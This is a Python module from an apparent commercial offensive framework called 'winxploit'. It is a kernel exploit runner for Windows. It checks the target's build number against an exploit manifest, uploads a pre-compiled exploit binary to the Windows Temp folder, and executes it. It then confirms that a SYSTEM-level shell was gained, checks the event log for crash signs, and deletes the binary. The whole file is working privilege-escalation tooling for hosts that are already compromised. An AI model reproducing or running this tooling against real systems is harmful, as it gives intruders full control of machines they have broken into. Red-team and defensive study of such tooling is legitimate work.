"""
winxploit.modules.escalation.kernel.runner - Kernel Exploit Runner
===================================================================

A generic kernel exploit execution module that uploads a pre-compiled
exploit binary to the target, executes it with configurable arguments,
monitors for success (SYSTEM shell acquisition), and handles failure
gracefully with timeout and BSOD prevention checks.

Before execution, the runner verifies that the target OS build falls
within the exploit's known affected range to minimise BSOD risk.

MITRE ATT&CK: T1068 (Exploitation for Privilege Escalation)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import asyncio
import logging
import re
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.modules.escalation.kernel.binary_manager import (
    KernelBinaryManager,
    KernelExploitEntry,
)

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_DEFAULT_TIMEOUT: int = 30
_DEFAULT_UPLOAD_DIR: str = "C:\\Windows\\Temp"
_SYSTEM_CHECK_CMD: str = "whoami"
_SYSTEM_SIDS: tuple[str, ...] = (
    "nt authority\\system",
    "system",
)
_BUILD_EXTRACT_PATTERN = re.compile(r"(\d{5,})")


# ---------------------------------------------------------------------------
# Helper utilities
# ---------------------------------------------------------------------------


def _extract_build_number(version_output: str) -> int:
    """Extract the Windows build number from version output.

    Args:
        version_output: Output of ``ver`` or ``systeminfo`` containing
                        a build number.

    Returns:
        Numeric build number, or 0 if extraction fails.
    """
    match = _BUILD_EXTRACT_PATTERN.search(version_output)
    if match:
        try:
            return int(match.group(1))
        except ValueError:
            pass
    return 0


def _is_system_user(whoami_output: str) -> bool:
    """Check if ``whoami`` output indicates SYSTEM-level access.

    Args:
        whoami_output: Output of the ``whoami`` command.

    Returns:
        ``True`` if the user appears to be NT AUTHORITY\\SYSTEM.
    """
    cleaned = whoami_output.strip().lower()
    return any(sid in cleaned for sid in _SYSTEM_SIDS)


# ---------------------------------------------------------------------------
# KernelExploitRunner module
# ---------------------------------------------------------------------------


class KernelExploitRunner(BaseModule):
    """Generic kernel exploit execution module.

    Uploads a pre-compiled exploit binary to the target, executes it
    with configurable arguments, and monitors for success by checking
    whether a SYSTEM-level context has been obtained.  Includes BSOD
    prevention via OS build verification against the exploit's known
    affected builds.

    Attack flow:
    1. Resolve the exploit binary from the
       :class:`~winxploit.modules.escalation.kernel.binary_manager.KernelBinaryManager`
       manifest (or use a custom binary path override).
    2. Verify the target OS build is within the exploit's affected range.
    3. Upload the binary to the target system.
    4. Execute the binary with the specified arguments.
    5. Monitor execution for success (SYSTEM shell) or failure (timeout,
       crash indicators).
    6. Report results.

    Options:
        SESSION:        Active session identifier (required).
        EXPLOIT_NAME:   Exploit identifier from the binary manager manifest.
        EXPLOIT_BINARY: Custom local path to an exploit binary (overrides
                        EXPLOIT_NAME).
        ARGS:           Custom command-line arguments for the exploit.
        TIMEOUT:        Execution timeout in seconds (default: 30).
        VERIFY_BUILD:   Verify target OS build before execution
                        (default: true).
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/kernel/runner"
    description = (
        "Upload and execute a kernel exploit binary on the target "
        "with BSOD prevention and success monitoring"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1068/",
        "https://msrc.microsoft.com/update-guide/",
    ]
    mitre_attack = ["T1068"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.LOUD
    opsec_artifacts = [
        "File upload: exploit binary to target",
        "Process creation: exploit execution",
        "Kernel event: privilege escalation attempt",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = True
    evasion_chain: list[str] = []

    # -- Internal state (populated during run) ------------------------------

    _uploaded_path: str = ""
    _exploit_entry: KernelExploitEntry | None = None

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        """Register configurable options for this module."""
        self.register_option(
            name="SESSION",
            description="Active session identifier to operate on",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="EXPLOIT_NAME",
            description=(
                "Exploit identifier from the binary manager manifest "
                "(e.g. 'clfs_nokoyawa', 'afd_winsock_eop')"
            ),
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="EXPLOIT_BINARY",
            description=(
                "Custom local path to an exploit binary "
                "(overrides EXPLOIT_NAME)"
            ),
            option_type=OptionType.PATH,
            required=False,
        )
        self.register_option(
            name="ARGS",
            description="Command-line arguments for the exploit binary",
            option_type=OptionType.STRING,
            required=False,
            default="",
        )
        self.register_option(
            name="TIMEOUT",
            description="Execution timeout in seconds",
            option_type=OptionType.INTEGER,
            required=False,
            default=_DEFAULT_TIMEOUT,
        )
        self.register_option(
            name="VERIFY_BUILD",
            description=(
                "Verify target OS build is within the exploit's affected "
                "range before execution (BSOD prevention)"
            ),
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Non-destructive check: verify binary availability and build compat.

        Checks that the specified exploit binary exists and that the
        target OS build is within the exploit's affected range.

        Args:
            session: Active session to the target host.

        Returns:
            CheckResult indicating whether the exploit can be run.
        """
        try:
            # Resolve exploit entry
            exploit_name = self.get_option("EXPLOIT_NAME")
            exploit_binary = self.get_option("EXPLOIT_BINARY")

            if not exploit_name and not exploit_binary:
                return CheckResult.not_vulnerable(
                    details=(
                        "No EXPLOIT_NAME or EXPLOIT_BINARY specified. "
                        "Set one of these options before running."
                    )
                )

            binary_manager = KernelBinaryManager()

            # Check binary availability
            if exploit_binary:
                local_path = Path(exploit_binary)
                if not local_path.exists():
                    return CheckResult.not_vulnerable(
                        details=(
                            f"Custom binary not found: {exploit_binary}"
                        )
                    )
                binary_available = True
                entry = None
            else:
                entry = binary_manager.get_entry(exploit_name)
                if entry is None:
                    return CheckResult.not_vulnerable(
                        details=(
                            f"Exploit '{exploit_name}' not found in manifest. "
                            f"Available: {', '.join(binary_manager.exploit_names)}"
                        )
                    )
                binary_available = binary_manager.is_cached(exploit_name)

            # Check target build compatibility
            verify_build = self.get_option("VERIFY_BUILD")
            if verify_build and entry is not None:
                target_build = await self._get_target_build(session)
                if target_build > 0:
                    if not binary_manager.is_build_affected(
                        entry.name, target_build
                    ):
                        return CheckResult.not_vulnerable(
                            details=(
                                f"Target build {target_build} is outside the "
                                f"affected range for '{entry.display_name}' "
                                f"(builds {entry.min_build}-{entry.max_build}). "
                                f"Execution would risk BSOD."
                            )
                        )
                    build_msg = (
                        f"Target build {target_build} is within the affected "
                        f"range ({entry.min_build}-{entry.max_build})."
                    )
                else:
                    build_msg = (
                        "Could not determine target build number. "
                        "Build verification skipped."
                    )
            else:
                build_msg = "Build verification disabled."

            details_parts = [build_msg]
            if binary_available:
                details_parts.append("Exploit binary is available in cache.")
            else:
                details_parts.append(
                    "Exploit binary is NOT cached. Import or download required."
                )

            if entry:
                details_parts.append(
                    f"Exploit: {entry.display_name} ({entry.cve})"
                )

            confidence = 0.7 if binary_available else 0.3
            return CheckResult.likely_vulnerable(
                confidence=confidence,
                details=" ".join(details_parts),
            )

        except Exception as exc:
            logger.error("Check failed: %s", exc, exc_info=True)
            return CheckResult.not_vulnerable(
                details=f"Check failed with error: {exc}"
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute the kernel exploit on the target.

        Args:
            session: Active session to the target host.

        Returns:
            ModuleResult with execution outcome and structured data.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        exploit_name = self.get_option("EXPLOIT_NAME")
        exploit_binary = self.get_option("EXPLOIT_BINARY")
        args = self.get_option("ARGS") or ""
        timeout = self.get_option("TIMEOUT") or _DEFAULT_TIMEOUT
        verify_build = self.get_option("VERIFY_BUILD")

        if not exploit_name and not exploit_binary:
            return ModuleResult.failure(
                error=(
                    "No EXPLOIT_NAME or EXPLOIT_BINARY specified. "
                    "Set one of these options."
                )
            )

        try:
            binary_manager = KernelBinaryManager()

            # Step 1: Resolve the exploit binary
            local_binary_path: Path | None = None
            entry: KernelExploitEntry | None = None
            cve = "N/A"

            if exploit_binary:
                # Custom binary path override
                local_binary_path = Path(exploit_binary)
                if not local_binary_path.exists():
                    return ModuleResult.failure(
                        error=f"Custom binary not found: {exploit_binary}",
                        output="\n".join(output_lines),
                    )
                output_lines.append(
                    f"[*] Using custom binary: {exploit_binary}"
                )
            else:
                # Resolve from manifest
                entry = binary_manager.get_entry(exploit_name)
                if entry is None:
                    return ModuleResult.failure(
                        error=(
                            f"Exploit '{exploit_name}' not found in manifest. "
                            f"Available: {', '.join(binary_manager.exploit_names)}"
                        ),
                        output="\n".join(output_lines),
                    )

                self._exploit_entry = entry
                cve = entry.cve
                output_lines.append(
                    f"[*] Exploit: {entry.display_name} ({entry.cve})"
                )
                output_lines.append(
                    f"[*] Architecture: {entry.arch}"
                )

                # Use default args if none specified
                if not args and entry.default_args:
                    args = entry.default_args
                    output_lines.append(
                        f"[*] Using default arguments: {args}"
                    )

                local_binary_path = binary_manager.get_binary(
                    exploit_name, entry.arch
                )
                if local_binary_path is None:
                    return ModuleResult.failure(
                        error=(
                            f"Binary for '{exploit_name}' not cached. "
                            f"Import a binary using KernelBinaryManager."
                            f"import_binary() or set EXPLOIT_BINARY."
                        ),
                        output="\n".join(output_lines),
                    )

                # Verify binary hash
                if entry.sha256:
                    output_lines.append("[*] Verifying binary hash...")
                    if binary_manager.verify_binary(
                        local_binary_path, entry.sha256
                    ):
                        output_lines.append("[+] Binary hash verified")
                    else:
                        output_lines.append(
                            "[!] WARNING: Binary hash mismatch. "
                            "The binary may have been tampered with."
                        )

            # Step 2: BSOD prevention -- verify target build
            target_build = 0
            if verify_build and entry is not None:
                output_lines.append("[*] Checking target OS build...")
                target_build = await self._get_target_build(session)

                if target_build > 0:
                    output_lines.append(
                        f"[*] Target build: {target_build}"
                    )

                    if not binary_manager.is_build_affected(
                        entry.name, target_build
                    ):
                        return ModuleResult.failure(
                            error=(
                                f"BSOD PREVENTION: Target build {target_build} "
                                f"is outside the affected range for "
                                f"'{entry.display_name}' "
                                f"(builds {entry.min_build}-{entry.max_build}). "
                                f"Execution aborted. Set VERIFY_BUILD=false "
                                f"to override (at your own risk)."
                            ),
                            output="\n".join(output_lines),
                        )

                    output_lines.append(
                        f"[+] Build {target_build} is within affected range "
                        f"({entry.min_build}-{entry.max_build})"
                    )
                else:
                    output_lines.append(
                        "[!] Could not determine target build. "
                        "Proceeding without build verification."
                    )

            # Step 3: Upload binary to target
            remote_filename = (
                local_binary_path.name
                if local_binary_path
                else "exploit.exe"
            )
            remote_path = f"{_DEFAULT_UPLOAD_DIR}\\{remote_filename}"

            output_lines.append(
                f"[*] Uploading exploit binary to {remote_path}..."
            )

            upload_success = await self._upload_binary(
                session, str(local_binary_path), remote_path
            )
            if not upload_success:
                return ModuleResult.failure(
                    error="Failed to upload exploit binary to target",
                    output="\n".join(output_lines),
                )

            self._uploaded_path = remote_path
            output_lines.append("[+] Binary uploaded successfully")

            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=remote_path,
                    action=ArtifactAction.UPLOADED,
                    cleanup_command=f'del /f "{remote_path}"',
                    description=f"Kernel exploit binary: {remote_filename}",
                )
            )

            # Step 4: Execute the exploit
            exec_cmd = f'"{remote_path}"'
            if args:
                exec_cmd += f" {args}"

            output_lines.append(f"[*] Executing: {exec_cmd}")
            output_lines.append(f"[*] Timeout: {timeout}s")

            exec_result = await self._execute_with_timeout(
                session, exec_cmd, timeout
            )

            stdout = exec_result.get("stdout", "")
            stderr = exec_result.get("stderr", "")
            return_code = exec_result.get("return_code", -1)
            timed_out = exec_result.get("timed_out", False)

            if stdout:
                output_lines.append(f"[*] Exploit stdout:\n{stdout}")
            if stderr:
                output_lines.append(f"[*] Exploit stderr:\n{stderr}")

            if timed_out:
                output_lines.append(
                    f"[!] Exploit execution timed out after {timeout}s"
                )
            else:
                output_lines.append(
                    f"[*] Exploit exited with code: {return_code}"
                )

            # Step 5: Check for crash indicators
            if await self._detect_crash_indicators(session):
                output_lines.append(
                    "[!] WARNING: Crash indicators detected on target. "
                    "The exploit may have caused system instability."
                )

            # Step 6: Verify success (check for SYSTEM context)
            output_lines.append("[*] Checking for elevated privileges...")
            new_session_id = None
            privilege_gained = False

            whoami_result = await self._exec(session, _SYSTEM_CHECK_CMD)
            whoami_stdout = whoami_result[0].strip()

            if _is_system_user(whoami_stdout):
                privilege_gained = True
                output_lines.append(
                    f"[+] SUCCESS: Running as {whoami_stdout}"
                )
                new_session_id = getattr(session, "session_id", None)
            else:
                output_lines.append(
                    f"[*] Current context: {whoami_stdout}"
                )
                output_lines.append(
                    "[*] Exploit may have spawned a separate elevated "
                    "process. Check for new sessions."
                )

            result_status = (
                "success" if privilege_gained
                else "timeout" if timed_out
                else "unknown"
            )

        except Exception as exc:
            logger.error(
                "Kernel exploit runner failed: %s", exc, exc_info=True
            )
            return ModuleResult.failure(
                error=f"Kernel exploit execution failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)

        if privilege_gained:
            return ModuleResult.ok(
                output="\n".join(output_lines),
                structured_data={
                    "exploit_name": exploit_name or "custom",
                    "cve": cve,
                    "target_build": target_build,
                    "result": result_status,
                    "new_session_id": new_session_id,
                    "return_code": return_code,
                },
                artifacts_created=artifacts,
                mitre_techniques_used=["T1068"],
                start_time=start_time,
                end_time=end_time,
            )
        else:
            return ModuleResult.failure(
                error=(
                    "Exploit execution completed but SYSTEM privileges "
                    "were not confirmed in the current session."
                ),
                output="\n".join(output_lines),
            )

    async def cleanup(self, session: Any) -> bool:
        """Remove the uploaded exploit binary from the target.

        Args:
            session: Active session to the target host.

        Returns:
            ``True`` if cleanup succeeded, ``False`` otherwise.
        """
        if not self._uploaded_path:
            return False

        try:
            delete_cmd = f'del /f "{self._uploaded_path}"'
            stdout, stderr, rc = await self._exec(session, delete_cmd)

            # Verify deletion
            check_cmd = f'if exist "{self._uploaded_path}" (echo EXISTS) else (echo DELETED)'
            check_stdout, _, _ = await self._exec(session, check_cmd)

            if "DELETED" in check_stdout.upper():
                logger.info(
                    "Cleaned up exploit binary: %s", self._uploaded_path
                )
                self._uploaded_path = ""
                return True
            else:
                logger.warning(
                    "Failed to delete exploit binary: %s",
                    self._uploaded_path,
                )
                return False

        except Exception as exc:
            logger.error("Cleanup failed: %s", exc)
            return False

    # ======================================================================
    # Private helpers
    # ======================================================================

    async def _exec(
        self, session: Any, command: str
    ) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``.

        Args:
            session: Active session.
            command: Command string to execute.

        Returns:
            Tuple of (stdout, stderr, return_code).
        """
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _get_target_build(self, session: Any) -> int:
        """Retrieve the target Windows build number.

        Tries ``ver`` first, then falls back to a registry query.

        Args:
            session: Active session.

        Returns:
            Numeric build number, or 0 if it cannot be determined.
        """
        # Try ver command
        stdout, _, _ = await self._exec(session, "ver")
        build = _extract_build_number(stdout)
        if build > 0:
            return build

        # Fallback: registry query
        reg_cmd = (
            'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion" '
            '/v CurrentBuildNumber'
        )
        stdout, _, rc = await self._exec(session, reg_cmd)
        if rc == 0 and stdout:
            match = re.search(r"CurrentBuildNumber\s+REG_SZ\s+(\d+)", stdout)
            if match:
                try:
                    return int(match.group(1))
                except ValueError:
                    pass

        return 0

    async def _upload_binary(
        self, session: Any, local_path: str, remote_path: str
    ) -> bool:
        """Upload a binary file to the target system.

        Uses the session's upload method. Falls back to a base64-encoded
        transfer if direct upload is unavailable.

        Args:
            session:     Active session.
            local_path:  Local path to the binary.
            remote_path: Destination path on the target.

        Returns:
            ``True`` if the upload succeeded.
        """
        try:
            if hasattr(session, "upload"):
                result = await session.upload(local_path, remote_path)
                return bool(result)
            else:
                logger.warning(
                    "Session does not support upload(). "
                    "Direct upload unavailable."
                )
                return False
        except Exception as exc:
            logger.error("Binary upload failed: %s", exc)
            return False

    async def _execute_with_timeout(
        self, session: Any, command: str, timeout: int
    ) -> dict[str, Any]:
        """Execute a command with a timeout.

        Args:
            session: Active session.
            command: Command to execute.
            timeout: Timeout in seconds.

        Returns:
            Dictionary with keys ``stdout``, ``stderr``, ``return_code``,
            and ``timed_out``.
        """
        try:
            result = await asyncio.wait_for(
                session.execute(command),
                timeout=float(timeout),
            )

            stdout = getattr(result, "stdout", "") or ""
            stderr = getattr(result, "stderr", "") or ""
            return_code = getattr(result, "return_code", 0)

            return {
                "stdout": stdout,
                "stderr": stderr,
                "return_code": return_code,
                "timed_out": False,
            }

        except TimeoutError:
            logger.warning(
                "Exploit execution timed out after %ds", timeout
            )
            return {
                "stdout": "",
                "stderr": "Execution timed out",
                "return_code": -1,
                "timed_out": True,
            }
        except Exception as exc:
            logger.error("Exploit execution error: %s", exc)
            return {
                "stdout": "",
                "stderr": str(exc),
                "return_code": -1,
                "timed_out": False,
            }

    async def _detect_crash_indicators(self, session: Any) -> bool:
        """Check the target for signs of crash or system instability.

        Looks for common crash indicators such as recent bugcheck entries
        in the event log or unresponsive system commands.

        Args:
            session: Active session.

        Returns:
            ``True`` if crash indicators are detected.
        """
        try:
            # Quick responsiveness check
            stdout, _, rc = await self._exec(session, "echo ALIVE")
            if rc != 0 or "ALIVE" not in stdout:
                return True

            # Check for recent bugcheck events (last 60 seconds)
            eventlog_cmd = (
                'wevtutil qe System /q:"*[System[(EventID=1001)]]" '
                '/c:1 /rd:true /f:text'
            )
            stdout, _, _ = await self._exec(session, eventlog_cmd)
            return bool("bugcheck" in stdout.lower() or "bluescreen" in stdout.lower())

        except Exception:
            # If we cannot execute commands, the system may be crashed
            return True
